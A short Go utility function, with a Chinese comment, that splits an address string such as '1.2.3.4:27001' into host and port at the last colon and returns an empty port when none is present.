// splitHostPort 拆分 "1.2.3.4:27001"，容错处理无端口的情况。
func splitHostPort(addr string) (string, string) {
	for i := len(addr) - 1; i >= 0; i-- {
		if addr[i] == ':' {
			return addr[:i], addr[i+1:]
		}
	}
	return addr, ""
}
